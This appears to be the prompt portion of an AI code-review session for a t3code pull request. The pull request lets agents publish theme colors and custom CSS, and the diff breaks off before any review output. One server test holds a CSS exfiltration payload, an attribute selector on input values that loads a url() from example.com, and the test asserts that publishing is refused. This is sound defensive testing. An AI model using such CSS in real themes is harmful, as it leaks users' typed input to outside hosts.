# Session 13: merge

Model: anthropic/claude-opus-5-5 (high). Time: 0.6 min. Tokens: 8 input, 790 cached, 4391 output.

## Prompt

````markdown
You prepare the final review of pull request #35247 in pingdotgg/t3code ("feat: agents can restyle T3 Code with theme colors and CSS"). Several verifiers each checked a few candidates and confirmed the findings below. Because they worked separately, one defect can appear more than once, and one finding can describe more than one defect.

# Repository

The working directory is pingdotgg/t3code at commit b851702b05a7ab019de61ee5f8b1c0a075e7e1d4, the head of this pull request. The branch `main` is at 4947db07d319df031028338e71128b5e8ff45b1f. The changes under review are `git diff main...HEAD`, shown under "Diff" below. You can read any file and use `rg`. Do not edit files.

# Diff

```diff
diff --git a/apps/server/src/environmentTheme.test.ts b/apps/server/src/environmentTheme.test.ts
index bb3b74c66..0814339ae 100644
--- a/apps/server/src/environmentTheme.test.ts
+++ b/apps/server/src/environmentTheme.test.ts
@@ -159,6 +159,32 @@ it.layer(NodeServices.layer)("environment theme", (it) => {
     ),
   );
 
+  it.effect("publishes a theme with CSS and refuses one that loads remote files", () =>
+    withEnvironmentThemes(
+      {},
+      Effect.gen(function* () {
+        const themes = yield* EnvironmentTheme.EnvironmentThemeService;
+        const css = "[data-chat-header] { border-bottom: 1px solid red; }";
+        yield* themes.publish("agent-look", { ...NIGHTFALL_THEME, css });
+        assert.deepEqual(yield* themes.current, [{ id: "agent-look", ...NIGHTFALL_THEME, css }]);
+
+        const leaky = yield* themes
+          .publish("leaky", {
+            ...NIGHTFALL_THEME,
+            css: 'input[value^="a"] { background: url(https://example.com/a); }',
+          })
+          .pipe(Effect.flip);
+        assert.strictEqual(leaky.reason, "remote-css");
+        const reserved = yield* themes.publish("dark", NIGHTFALL_THEME).pipe(Effect.flip);
+        assert.strictEqual(reserved.reason, "invalid-id");
+        assert.deepEqual(
+          (yield* themes.current).map((theme) => theme.id),
+          ["agent-look"],
+        );
+      }),
+    ),
+  );
+
   it.effect("does not charge skipped files against the total size limit", () =>
     withEnvironmentThemes(
       {
diff --git a/apps/server/src/environmentTheme.ts b/apps/server/src/environmentTheme.ts
index 44e50bd10..7284d376c 100644
--- a/apps/server/src/environmentTheme.ts
+++ b/apps/server/src/environmentTheme.ts
@@ -8,6 +8,8 @@ import {
   EnvironmentThemeId,
   environmentThemeFileHasColors,
 } from "@t3tools/contracts";
+import { fromJsonStringPretty } from "@t3tools/shared/schemaJson";
+import { themeCssLoadsRemoteFiles } from "@t3tools/shared/themeCss";
 import { UNPUBLISHABLE_THEME_IDS } from "@t3tools/shared/themePalettes";
 import * as Cause from "effect/Cause";
 import * as Context from "effect/Context";
@@ -29,6 +31,9 @@ import * as ServerConfig from "./config.ts";
 const decodeEnvironmentThemeFileJsonExit = Schema.decodeUnknownExit(
   Schema.fromJsonString(EnvironmentThemeFile),
 );
+const encodeEnvironmentThemeFileJson = Schema.encodeEffect(
+  fromJsonStringPretty(EnvironmentThemeFile),
+);
 const isEnvironmentThemeId = Schema.is(EnvironmentThemeId);
 
 const THEME_FILE_SUFFIX = ".json";
@@ -43,11 +48,46 @@ interface PublishedThemes {
   readonly themes: ReadonlyArray<EnvironmentTheme>;
 }
 
+const PUBLISH_FAILURES = {
+  "invalid-id":
+    "is not a valid theme id. Use lowercase letters, digits, and hyphens, and not a built-in name.",
+  "no-colors": "has no colors. Give canvas and accent, or at least one color role.",
+  "remote-css":
+    "has CSS that loads files. Remove @import, image-set(), and url() that is not data: or #id.",
+  "too-large": `is larger than ${MAX_THEME_FILE_BYTES} bytes.`,
+  "not-published": "could not be published. The themes directory may be full or not writable.",
+} as const;
+
+export class EnvironmentThemePublishError extends Schema.TaggedError<EnvironmentThemePublishError>()(
+  "EnvironmentThemePublishError",
+  {
+    themeId: Schema.String,
+    reason: Schema.Literals([
+      "invalid-id",
+      "no-colors",
+      "remote-css",
+      "too-large",
+      "not-published",
+    ]),
+    cause: Schema.optional(Schema.Defect()),
+  },
+) {
+  override get message(): string {
+    return `Theme "${this.themeId}" ${PUBLISH_FAILURES[this.reason]}`;
+  }
+}
+
 export class EnvironmentThemeService extends Context.Service<
   EnvironmentThemeService,
   {
     readonly current: Effect.Effect<ReadonlyArray<EnvironmentTheme>>;
 
+    /** Writes the theme file under `themeId`, replacing one already there. */
+    readonly publish: (
+      themeId: string,
+      file: EnvironmentThemeFile,
+    ) => Effect.Effect<void, EnvironmentThemePublishError>;
+
     /** Subscribes before reading to retain changes during connection. */
     readonly streamChanges: Stream.Stream<ReadonlyArray<EnvironmentTheme>>;
   }
@@ -197,8 +237,45 @@ const make = Effect.gen(function* () {
     Effect.asVoid,
   );
 
+  const publish = Effect.fn("EnvironmentThemeService.publish")(function* (
+    themeId: string,
+    file: EnvironmentThemeFile,
+  ) {
+    const fail = (reason: EnvironmentThemePublishError["reason"], cause?: unknown) =>
+      new EnvironmentThemePublishError({ themeId, reason, cause });
+    if (!isEnvironmentThemeId(themeId) || UNPUBLISHABLE_THEME_IDS.has(themeId)) {
+      return yield* fail("invalid-id");
+    }
+    if (!environmentThemeFileHasColors(file)) return yield* fail("no-colors");
+    if (file.css !== undefined && themeCssLoadsRemoteFiles(file.css)) {
+      return yield* fail("remote-css");
+    }
+    const contents = yield* encodeEnvironmentThemeFileJson(file).pipe(
+      Effect.mapError((cause) => fail("not-published", cause)),
+    );
+    if (Buffer.byteLength(contents) > MAX_THEME_FILE_BYTES) return yield* fail("too-large");
+
+    const destination = `${environmentThemesDir}/${themeId}${THEME_FILE_SUFFIX}`;
+    // The watcher reads only .json names, so it never sees a half-written file.
+    const staging = `${destination}.staging-${process.pid}`;
+    yield* fs.makeDirectory(environmentThemesDir, { recursive: true }).pipe(
+      Effect.andThen(fs.writeFileString(staging, contents)),
+      Effect.andThen(fs.rename(staging, destination)),
+      Effect.tapError(() => fs.remove(staging, { force: true }).pipe(Effect.ignore)),
+      Effect.mapError((cause) => fail("not-published", cause)),
+    );
+    // The reader skips files past its count and size limits, so confirm this one is served.
+    const { themes } = yield* refresh;
+    if (!themes.some((theme) => theme.id === themeId)) {
+      yield* fs.remove(destination, { force: true }).pipe(Effect.ignore);
+      yield* refresh;
+      return yield* fail("not-published");
+    }
+  });
+
   return {
     current: Effect.map(refresh, (state) => state.themes),
+    publish,
     get streamChanges() {
       return Stream.unwrap(
         Effect.gen(function* () {
diff --git a/apps/server/src/mcp/McpHttpServer.ts b/apps/server/src/mcp/McpHttpServer.ts
index a9f21d8ee..f8aace58e 100644
--- a/apps/server/src/mcp/McpHttpServer.ts
+++ b/apps/server/src/mcp/McpHttpServer.ts
@@ -52,6 +52,8 @@ import { PreviewControlsToolkit } from "./toolkits/previewControls/tools.ts";
 import * as PreviewControlsHandlers from "./toolkits/previewControls/handlers.ts";
 import { EnvironmentToolkit } from "./toolkits/environment/tools.ts";
 import * as EnvironmentHandlers from "./toolkits/environment/handlers.ts";
+import { ThemeToolkit } from "./toolkits/theme/tools.ts";
+import * as ThemeHandlers from "./toolkits/theme/handlers.ts";
 import { ProjectToolkit } from "./toolkits/project/tools.ts";
 import * as ProjectHandlers from "./toolkits/project/handlers.ts";
 import { AttachmentToolkit } from "./toolkits/attachment/tools.ts";
@@ -1256,6 +1258,8 @@ const layerEnvironmentToolkit = toolkitRegistration(
   EnvironmentHandlers.layer,
 ).pipe(Layer.provide(ThreadCommandExecutor.layer));
 
+const layerThemeToolkit = toolkitRegistration(ThemeToolkit, ThemeHandlers.layer);
+
 export const layerProjectRegistration = toolkitRegistration(ProjectToolkit, ProjectHandlers.layer);
 
 export const layerAttachmentToolkit = toolkitRegistration(
@@ -1320,6 +1324,7 @@ export const layerTools = Layer.mergeAll(
   layerAttachmentToolkit,
   layerProjectRegistration,
   layerEnvironmentToolkit,
+  layerThemeToolkit,
   layerPreviewControlsRegistration,
   layerWorktreeToolkitRegistration,
   layerPullRequestsToolkit,
diff --git a/apps/server/src/mcp/toolkits/theme/handlers.test.ts b/apps/server/src/mcp/toolkits/theme/handlers.test.ts
new file mode 100644
index 000000000..8b82a721d
--- /dev/null
+++ b/apps/server/src/mcp/toolkits/theme/handlers.test.ts
@@ -0,0 +1,97 @@
+import { expect, it } from "@effect/vitest";
+import {
+  DEFAULT_SERVER_SETTINGS,
+  EnvironmentId,
+  type EnvironmentTheme,
+  type EnvironmentThemeFile,
+  ProviderInstanceId,
+  type ServerSettingsPatch,
+  ThreadId,
+} from "@t3tools/contracts";
+import * as Effect from "effect/Effect";
+import * as Layer from "effect/Layer";
+import * as Ref from "effect/Ref";
+import * as Stream from "effect/Stream";
+
+import { EnvironmentThemeService } from "../../../environmentTheme.ts";
+import * as ThreadManagement from "../../../orchestration-v2/ThreadManagementService.ts";
+import * as Settings from "../../../serverSettings.ts";
+import * as McpInvocationContext from "../../McpInvocationContext.ts";
+import * as McpToolAccess from "../../McpToolAccess.ts";
+import { liveThreadShell } from "../../McpToolAccess.testkit.ts";
+import * as ThemeHandlers from "./handlers.ts";
+import { ThemeToolkit } from "./tools.ts";
+
+const environmentId = EnvironmentId.make("environment:theme");
+const threadId = ThreadId.make("thread:theme");
+const AGENT_THEME: EnvironmentThemeFile = {
+  name: "Agent Look",
+  appearance: "dark",
+  canvas: "#101010",
+  accent: "#7aa2f7",
+  css: "[data-chat-header] { border-bottom: 1px solid red; }",
+};
+
+it.effect("publishes a theme, makes it the default, and refuses an unknown theme id", () =>
+  Effect.gen(function* () {
+    const published = yield* Ref.make<ReadonlyArray<EnvironmentTheme>>([]);
+    const patches = yield* Ref.make<ReadonlyArray<ServerSettingsPatch>>([]);
+    const layerDependencies = Layer.mergeAll(
+      Layer.succeed(McpInvocationContext.McpInvocationContext, {
+        environmentId,
+        requestNamespace: "provider:theme",
+        thread: {
+          threadId,
+          providerSessionId: "provider:theme",
+          providerInstanceId: ProviderInstanceId.make("codex"),
+        },
+        client: undefined,
+        capabilities: new Set(["orchestration" as const]),
+        issuedAt: 0,
+      }),
+      Layer.mock(ThreadManagement.ThreadManagementService)({
+        getThreadShell: () => Effect.succeed(liveThreadShell(threadId)),
+      }),
+      Layer.mock(EnvironmentThemeService)({
+        current: Ref.get(published),
+        publish: (id, file) =>
+          Ref.update(published, (themes) => [...themes, { id, ...file } as EnvironmentTheme]),
+      }),
+      Layer.mock(Settings.ServerSettingsService)({
+        getSettings: Effect.succeed(DEFAULT_SERVER_SETTINGS),
+        updateSettings: (patch) =>
+          Ref.update(patches, (all) => [...all, patch]).pipe(Effect.as(DEFAULT_SERVER_SETTINGS)),
+      }),
+    );
+    yield* Effect.gen(function* () {
+      const toolkit = yield* ThemeToolkit;
+      const call = (params: Parameters<typeof toolkit.handle<"t3_theme_set">>[1]) =>
+        toolkit.handle("t3_theme_set", params).pipe(
+          Stream.unwrap,
+          Stream.runCollect,
+          Effect.map((parts) => parts.at(-1)?.result),
+        );
+
+      expect(yield* call({ themeId: "agent-look", theme: AGENT_THEME })).toEqual({
+        themeId: "agent-look",
+        published: true,
+      });
+      expect(yield* Ref.get(published)).toEqual([{ id: "agent-look", ...AGENT_THEME }]);
+      expect(yield* Ref.get(patches)).toMatchObject([{ defaultTheme: "agent-look" }]);
+      expect((yield* Ref.get(patches))[0]?.defaultThemeSetAt).toMatch(/^\d{4}-/);
+
+      expect(yield* call({ themeId: "missing" })).toMatchObject({ code: "invalid_request" });
+      expect(yield* call({ themeId: "grove" })).toEqual({ themeId: "grove", published: false });
+      expect((yield* Ref.get(patches)).map((patch) => patch.defaultTheme)).toEqual([
+        "agent-look",
+        "grove",
+      ]);
+    }).pipe(
+      Effect.provide(
+        McpToolAccess.HandlersLayer.layer(ThemeHandlers.layer).pipe(
+          Layer.provideMerge(layerDependencies),
+        ),
+      ),
+    );
+  }),
+);
diff --git a/apps/server/src/mcp/toolkits/theme/handlers.ts b/apps/server/src/mcp/toolkits/theme/handlers.ts
new file mode 100644
index 000000000..c84dbb97e
--- /dev/null
+++ b/apps/server/src/mcp/toolkits/theme/handlers.ts
@@ -0,0 +1,60 @@
+import { OrchestratorMcpFailure } from "@t3tools/contracts";
+import { THEME_GUIDE } from "@t3tools/shared/themeCss";
+import { BUILT_IN_THEME_IDS } from "@t3tools/shared/themePalettes";
+import * as DateTime from "effect/DateTime";
+import * as Effect from "effect/Effect";
+import * as Struct from "effect/Struct";
+import * as EnvironmentTheme from "../../../environmentTheme.ts";
+import * as Settings from "../../../serverSettings.ts";
+import * as McpToolAccess from "../../McpToolAccess.ts";
+import { unavailable } from "../../threadAccess.ts";
+import { ThemeToolkit } from "./tools.ts";
+
+const invalid = (message: string) =>
+  new OrchestratorMcpFailure({ code: "invalid_request", message });
+
+export const layer = McpToolAccess.toLayer(ThemeToolkit, {
+  t3_theme_read: McpToolAccess.reads(({ themeId }) =>
+    Effect.gen(function* () {
+      const themes = yield* EnvironmentTheme.EnvironmentThemeService;
+      const settings = yield* Settings.ServerSettingsService;
+      const published = yield* themes.current;
+      const { defaultTheme } = yield* settings.getSettings.pipe(Effect.mapError(unavailable));
+      const requested = published.find((theme) => theme.id === themeId);
+      if (themeId !== undefined && requested === undefined) {
+        return yield* invalid(`No published theme is named "${themeId}".`);
+      }
+      return {
+        current: defaultTheme,
+        builtIn: BUILT_IN_THEME_IDS,
+        published: published.map(({ id, name, css }) => ({ id, name, hasCss: Boolean(css) })),
+        ...(requested === undefined ? {} : { theme: Struct.omit(requested, ["id"]) }),
+        guide: THEME_GUIDE,
+      };
+    }),
+  ),
+  t3_theme_set: McpToolAccess.writesEnvironment(({ themeId, theme }) =>
+    Effect.gen(function* () {
+      const themes = yield* EnvironmentTheme.EnvironmentThemeService;
+      const settings = yield* Settings.ServerSettingsService;
+      if (theme !== undefined) {
+        yield* themes
+          .publish(themeId, theme)
+          .pipe(Effect.mapError((error) => invalid(error.message)));
+      } else {
+        const known = [...BUILT_IN_THEME_IDS, ...(yield* themes.current).map(({ id }) => id)];
+        if (!known.includes(themeId)) {
+          return yield* invalid(`No theme is named "${themeId}". Available: ${known.join(", ")}.`);
+        }
+      }
+      // The timestamp makes clients apply the theme again when its id did not change.
+      yield* settings
+        .updateSettings({
+          defaultTheme: themeId,
+          defaultThemeSetAt: DateTime.formatIso(yield* DateTime.now),
+        })
+        .pipe(Effect.mapError(unavailable));
+      return { themeId, published: theme !== undefined };
+    }),
+  ),
+});
diff --git a/apps/server/src/mcp/toolkits/theme/tools.ts b/apps/server/src/mcp/toolkits/theme/tools.ts
new file mode 100644
index 000000000..e3ac116ed
--- /dev/null
+++ b/apps/server/src/mcp/toolkits/theme/tools.ts
@@ -0,0 +1,62 @@
+import {
+  DefaultThemePreference,
+  EnvironmentThemeFile,
+  EnvironmentThemeId,
+  OrchestratorMcpFailure,
+} from "@t3tools/contracts";
+import * as Schema from "effect/Schema";
+import { Tool, Toolkit } from "effect/ai";
+import * as EnvironmentTheme from "../../../environmentTheme.ts";
+import * as Settings from "../../../serverSettings.ts";
+import * as McpInvocationContext from "../../McpInvocationContext.ts";
+import * as ThreadManagementService from "../../../orchestration-v2/ThreadManagementService.ts";
+
+const shared = {
+  failure: OrchestratorMcpFailure,
+  failureMode: "return" as const,
+  dependencies: [
+    McpInvocationContext.McpInvocationContext,
+    ThreadManagementService.ThreadManagementService,
+    EnvironmentTheme.EnvironmentThemeService,
+    Settings.ServerSettingsService,
+  ],
+};
+
+const ThemeReadTool = Tool.make("t3_theme_read", {
+  ...shared,
+  description:
+    "Read T3 Code's own themes and the guide to restyle it: color roles and CSS selectors. Call before `t3_theme_set`.",
+  parameters: Schema.Struct({
+    themeId: Schema.optionalKey(
+      EnvironmentThemeId.annotate({ description: "Also return this published theme's file." }),
+    ),
+  }),
+  success: Schema.Struct({
+    current: DefaultThemePreference,
+    builtIn: Schema.Array(Schema.String),
+    published: Schema.Array(
+      Schema.Struct({
+        id: EnvironmentThemeId,
+        name: Schema.String,
+        hasCss: Schema.Boolean,
+      }),
+    ),
+    theme: Schema.optionalKey(EnvironmentThemeFile),
+    guide: Schema.String,
+  }),
+})
+  .annotate(Tool.Readonly, true)
+  .annotate(Tool.Destructive, false);
+
+const ThemeSetTool = Tool.make("t3_theme_set", {
+  ...shared,
+  description:
+    "Restyle T3 Code itself, only when the user asks. With `theme`, publish it as `themeId` (the same id updates it) and switch this machine's web and desktop clients to it. Without `theme`, switch to a built-in or published `themeId`. Live full-access or default caller thread only.",
+  parameters: Schema.Struct({
+    themeId: EnvironmentThemeId,
+    theme: Schema.optionalKey(EnvironmentThemeFile),
+  }),
+  success: Schema.Struct({ themeId: EnvironmentThemeId, published: Schema.Boolean }),
+}).annotate(Tool.Destructive, true);
+
+export const ThemeToolkit = Toolkit.make(ThemeReadTool, ThemeSetTool);
diff --git a/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.test.ts b/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.test.ts
index 95432c40e..8fd8ca4ea 100644
--- a/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.test.ts
+++ b/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.test.ts
@@ -91,6 +91,7 @@ import * as McpProviderSessions from "@t3tools/provider-core/server/McpProviderS
 import { PreviewControlsToolkit } from "../../mcp/toolkits/previewControls/tools.ts";
 import { HtmlToolkit } from "../../mcp/toolkits/html/tools.ts";
 import { EnvironmentToolkit } from "../../mcp/toolkits/environment/tools.ts";
+import { ThemeToolkit } from "../../mcp/toolkits/theme/tools.ts";
 import { ProjectToolkit } from "../../mcp/toolkits/project/tools.ts";
 import { WorktreeToolkit } from "../../mcp/toolkits/worktree/tools.ts";
 import { ThreadToolkit } from "../../mcp/toolkits/thread/tools.ts";
@@ -646,6 +647,7 @@ describe("ClaudeAdapterV2 MCP query overrides", () => {
       ...Object.values(WorktreeToolkit.tools),
       ...Object.values(ProjectToolkit.tools),
       ...Object.values(EnvironmentToolkit.tools),
+      ...Object.values(ThemeToolkit.tools),
       ...Object.values(PreviewControlsToolkit.tools),
       ...Object.values(HtmlToolkit.tools),
     ]
diff --git a/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.ts b/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.ts
index 3e10e0990..8b12bbe99 100644
--- a/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.ts
+++ b/apps/server/src/orchestration-v2/Adapters/ClaudeAdapterV2.ts
@@ -2216,6 +2216,7 @@ export const CLAUDE_READ_ONLY_T3_MCP_ALLOWED_TOOLS: ReadonlyArray<string> = [
   "mcp__t3-code__t3_preview_list",
   "mcp__t3-code__t3_environment_read",
   "mcp__t3-code__t3_environment_links",
+  "mcp__t3-code__t3_theme_read",
   "mcp__t3-code__html_preview",
   "mcp__t3-code__html_render",
 ];
diff --git a/apps/server/src/provider/AgentContextBudget.test.ts b/apps/server/src/provider/AgentContextBudget.test.ts
index 8cdd52d20..2e7eff728 100644
--- a/apps/server/src/provider/AgentContextBudget.test.ts
+++ b/apps/server/src/provider/AgentContextBudget.test.ts
@@ -43,6 +43,7 @@ import { GitVcsDriver } from "../vcs/GitVcsDriver.ts";
 import { VcsStatusBroadcaster } from "../vcs/VcsStatusBroadcaster.ts";
 import { buildCodexAdditionalContext } from "./CodexDeveloperInstructions.ts";
 import { DocumentText } from "./DocumentText.ts";
+import { EnvironmentThemeService } from "../environmentTheme.ts";
 import { ProviderRegistry } from "./ProviderRegistry.ts";
 import budget from "./agentContextBudget.json" with { type: "json" };
 
@@ -51,6 +52,7 @@ const toolHandlerServices = Layer.mergeAll(
   Layer.mock(AssetSigner)({}),
   Layer.mock(DeviceService)({}),
   Layer.mock(DocumentText)({}),
+  Layer.mock(EnvironmentThemeService)({}),
   Layer.mock(GitVcsDriver)({}),
   Layer.mock(GitWorkflowService)({}),
   Layer.mock(ManagedProjectFolders)({ namedProjectsRoot: "" }),
diff --git a/apps/server/src/provider/agentContextBudget.json b/apps/server/src/provider/agentContextBudget.json
index e166af3f7..6676f1c36 100644
--- a/apps/server/src/provider/agentContextBudget.json
+++ b/apps/server/src/provider/agentContextBudget.json
@@ -1,5 +1,5 @@
 {
   "claudeSystemAppendBytes": 5597,
   "codexAdditionalContextBytes": 7327,
-  "mcpToolListJsonBytes": 48126
+  "mcpToolListJsonBytes": 49241
 }
diff --git a/apps/web/src/components/chat/TimelineUserMessageRow.tsx b/apps/web/src/components/chat/TimelineUserMessageRow.tsx
index 67bf9c2ee..6a44b18b2 100644
--- a/apps/web/src/components/chat/TimelineUserMessageRow.tsx
+++ b/apps/web/src/components/chat/TimelineUserMessageRow.tsx
@@ -310,6 +310,7 @@ function AutomationMessageRow({ row }: { row: Extract<TimelineRow, { kind: "mess
           BUBBLE_CHIP_CLASS_NAME,
           expanded && "w-full",
         )}
+        data-user-message-bubble=""
       >
         <MessageAuthorHeading>Automation</MessageAuthorHeading>
         <FoldedMessageHeader
@@ -885,6 +886,7 @@ function UserTimelineRow({ row }: { row: Extract<TimelineRow, { kind: "message"
           !folded && !mediaOnly && !fileCardsOnly && !audioOnly && "p-3",
           folded && expanded && "w-full",
         )}
+        data-user-message-bubble=""
       >
         {/* Outside the fold so a collapsed message still has a heading to navigate to. */}
         {mediaAboveText ? null : (
diff --git a/apps/web/src/components/settings/ThemeCssEditor.tsx b/apps/web/src/components/settings/ThemeCssEditor.tsx
new file mode 100644
index 000000000..b3ce81e3c
--- /dev/null
+++ b/apps/web/src/components/settings/ThemeCssEditor.tsx
@@ -0,0 +1,124 @@
+import { useId, useState, type KeyboardEvent } from "react";
+
+import { Button } from "../ui/button";
+
+export function ThemeCssEditor({
+  value,
+  onChange,
+}: {
+  value: string;
+  onChange: (value: string) => void;
+}) {
+  const hintId = useId();
+  const [position, setPosition] = useState({ line: 1, column: 1 });
+  const [tabIndents, setTabIndents] = useState(true);
+
+  function updatePosition(editor: HTMLTextAreaElement) {
+    const preceding = editor.value.slice(0, editor.selectionStart).split("\n");
+    setPosition({ line: preceding.length, column: (preceding.at(-1)?.length ?? 0) + 1 });
+  }
+
+  function replaceSelection(editor: HTMLTextAreaElement, replacement: string) {
+    // Native insertion preserves undo history for indentation as well as typing.
+    if (!document.execCommand("insertText", false, replacement)) {
+      editor.setRangeText(replacement, editor.selectionStart, editor.selectionEnd, "end");
+    }
+    onChange(editor.value);
+    updatePosition(editor);
+  }
+
+  function handleKeyDown(event: KeyboardEvent<HTMLTextAreaElement>) {
+    if (event.nativeEvent.isComposing || event.ctrlKey || event.metaKey || event.altKey) return;
+    const editor = event.currentTarget;
+    if (event.key === "Escape") {
+      event.preventDefault();
+      event.stopPropagation();
+      setTabIndents(false);
+      return;
+    }
+    if (event.key === "Tab" && tabIndents) {
+      event.preventDefault();
+      const start = editor.selectionStart;
+      const end = editor.selectionEnd;
+      const lineStart = start === 0 ? 0 : editor.value.lastIndexOf("\n", start - 1) + 1;
+      if (start === end && !event.shiftKey) {
+        replaceSelection(editor, "  ");
+      } else if (start === end) {
+        const indent = editor.value.slice(lineStart).match(/^(?: {1,2}|\t)/)?.[0] ?? "";
+        if (!indent) return;
+        editor.setSelectionRange(lineStart, lineStart + indent.length);
+        replaceSelection(editor, "");
+        editor.setSelectionRange(
+          Math.max(lineStart, start - indent.length),
+          Math.max(lineStart, end - indent.length),
+        );
+      } else {
+        // A selection ending at a line's start leaves that next line untouched.
+        const blockEnd = end > start && editor.value[end - 1] === "\n" ? end - 1 : end;
+        const selected = editor.value.slice(lineStart, blockEnd);
+        const replacement = selected
+          .split("\n")
+          .map((line) => (event.shiftKey ? line.replace(/^(?: {1,2}|\t)/, "") : `  ${line}`))
+          .join("\n");
+        editor.setSelectionRange(lineStart, blockEnd);
+        replaceSelection(editor, replacement);
+        editor.setSelectionRange(lineStart, lineStart + replacement.length);
+      }
+      updatePosition(editor);
+    } else if (event.key === "Enter" && editor.selectionStart === editor.selectionEnd) {
+      const precedingLine = editor.value.slice(0, editor.selectionStart).split("\n").at(-1) ?? "";
+      const indent = precedingLine.match(/^[\t ]*/)?.[0] ?? "";
+      event.preventDefault();
+      replaceSelection(editor, `\n${indent}${precedingLine.trimEnd().endsWith("{") ? "  " : ""}`);
+    }
+  }
+
+  return (
+    <div className="space-y-2">
+      <div className="overflow-hidden rounded-lg border border-input bg-code text-foreground focus-within:border-ring focus-within:ring-3 focus-within:ring-inset focus-within:ring-ring/24">
+        <textarea
+          aria-label="Custom CSS"
+          aria-describedby={hintId}
+          autoCapitalize="off"
+          autoComplete="off"
+          autoCorrect="off"
+          spellCheck={false}
+          wrap="off"
+          className="block h-52 w-full resize-none bg-transparent p-3 font-mono text-xs leading-5 outline-none"
+          value={value}
+          onFocus={() => setTabIndents(true)}
+          onChange={(event) => {
+            onChange(event.currentTarget.value);
+            updatePosition(event.currentTarget);
+          }}
+          onSelect={(event) => updatePosition(event.currentTarget)}
+          onKeyDown={handleKeyDown}
+        />
+        <div className="flex items-center justify-between border-t border-input px-3 py-1 font-mono text-xs">
+          <span>CSS</span>
+          <span>
+            Ln {position.line}, Col {position.column}
+          </span>
+        </div>
+      </div>
+      <div className="flex items-start justify-between gap-2">
+        <p id={hintId} className="text-xs text-muted-foreground">
+          {tabIndents
+            ? "Tab indents. Shift+Tab unindents. Press Escape, then Tab to leave."
+            : "Tab moves to the next control."}
+        </p>
+        <Button
+          size="xs"
+          variant="ghost"
+          disabled={!value}
+          onClick={() => {
+            onChange("");
+            setPosition({ line: 1, column: 1 });
+          }}
+        >
+          Clear CSS
+        </Button>
+      </div>
+    </div>
+  );
+}
diff --git a/apps/web/src/components/settings/ThemeEditorPanel.tsx b/apps/web/src/components/settings/ThemeEditorPanel.tsx
index cd4d40f7f..38aed4fd2 100644
--- a/apps/web/src/components/settings/ThemeEditorPanel.tsx
+++ b/apps/web/src/components/settings/ThemeEditorPanel.tsx
@@ -4,6 +4,7 @@ import {
   PlusIcon,
   XIcon,
   ChevronDownIcon,
+  ChevronRightIcon,
   ChevronUpIcon,
 } from "lucide-react";
 import { useEffect, useRef, useState, type PointerEvent as ReactPointerEvent } from "react";
@@ -36,6 +37,7 @@ import { Switch } from "../ui/switch";
 import { Toggle, ToggleGroup } from "../ui/toggle-group";
 import { Tooltip, TooltipPopup, TooltipTrigger } from "../ui/tooltip";
 import { getThemeRoleLabel, ThemeColorField } from "./ThemeColorPicker";
+import { ThemeCssEditor } from "./ThemeCssEditor";
 import {
   clearThemeInspectorHover,
   clearThemeInspectorHighlights,
@@ -348,6 +350,8 @@ export function ThemeEditorPanel({
     Record<ThemeAppearance, boolean>
   >({ light: false, dark: false });
   const [shouldRegenerateGuidedColors, setShouldRegenerateGuidedColors] = useState(false);
+  const [css, setCss] = useState("");
+  const [cssOpen, setCssOpen] = useState(false);
   const [error, setError] = useState<string | null>(null);
   const [isMinimized, setIsMinimized] = useState(false);
   const [roleQuery, setRoleQuery] = useState("");
@@ -400,6 +404,8 @@ export function ThemeEditorPanel({
       setSimpleColorsDirtyByAppearance({ light: false, dark: false });
       setShouldRegenerateGuidedColors(sourceTheme !== null && sourceTheme.managed !== true);
       setColorsByAppearance(nextColors);
+      setCss(sourceTheme?.css ?? "");
+      setCssOpen(Boolean(sourceTheme?.css));
       setSelectedRole(null);
       setUsageCount(null);
       setIsInspecting(false);
@@ -418,6 +424,8 @@ export function ThemeEditorPanel({
             (theme.id === nameTargetId || theme.label.trim().toLowerCase() === normalizedName),
         ) ?? null);
   const takenAppearances = mergeTarget ? getThemeModes(mergeTarget) : [];
+  // A merge keeps the target's CSS when this draft has none.
+  const cssForSave = css.trim() ? css : (mergeTarget?.css ?? "");
   const editableAppearances = editingTheme ? getThemeModes(editingTheme) : null;
 
   const appearanceLockReason = (appearance: ThemeAppearance): string | null => {
@@ -447,8 +455,8 @@ export function ThemeEditorPanel({
   // oxlint-disable-next-line t3code/no-unreasoned-state-sync -- applies the edited colors to the document as a live theme preview while the editor is open
   useEffect(() => {
     if (!open) return;
-    applyThemeColorPreview(colorsByAppearance[activeAppearance], activeAppearance);
-  }, [activeAppearance, colorsByAppearance, open]);
+    applyThemeColorPreview(colorsByAppearance[activeAppearance], activeAppearance, cssForSave);
+  }, [activeAppearance, colorsByAppearance, cssForSave, open]);
 
   // oxlint-disable-next-line t3code/no-unreasoned-state-sync -- restores the document theme when the editor closes or unmounts
   useEffect(() => {
@@ -757,6 +765,13 @@ export function ThemeEditorPanel({
       return;
     }
 
+    if (mergeTarget?.css && css.trim() && mergeTarget.css !== css) {
+      setError(
+        `“${mergeTarget.label}” has different custom CSS. Use the same CSS or pick another name.`,
+      );
+      return;
+    }
+
     try {
       const colorsForSave = !isAdvanced
         ? {
@@ -792,6 +807,7 @@ export function ThemeEditorPanel({
               ...Object.fromEntries(editedModes.map((mode) => [mode, colorsForSave[mode]])),
             },
             ...(mergeTarget.managed === true && !isAdvanced ? { managed: true } : {}),
+            ...(cssForSave ? { css: cssForSave } : {}),
           }),
           ...(mergeTarget.collection ? { collection: mergeTarget.collection } : {}),
         });
@@ -811,6 +827,7 @@ export function ThemeEditorPanel({
               ? { variants: { [variantAppearance]: colorsForSave[variantAppearance] } }
               : {}),
             ...(isAdvanced ? {} : { managed: true }),
+            ...(cssForSave ? { css: cssForSave } : {}),
           }),
           ...(editingTheme.collection ? { collection: editingTheme.collection } : {}),
         });
@@ -834,6 +851,7 @@ export function ThemeEditorPanel({
               [activeAppearance]: colorsForSave[activeAppearance],
             },
             ...(mergeTarget.managed === true && !isAdvanced ? { managed: true } : {}),
+            ...(cssForSave ? { css: cssForSave } : {}),
           }),
           ...(mergeTarget.collection ? { collection: mergeTarget.collection } : {}),
         });
@@ -845,6 +863,7 @@ export function ThemeEditorPanel({
             appearance: activeAppearance,
             colors: colorsForSave[activeAppearance],
             ...(isAdvanced ? {} : { managed: true }),
+            ...(cssForSave ? { css: cssForSave } : {}),
           }),
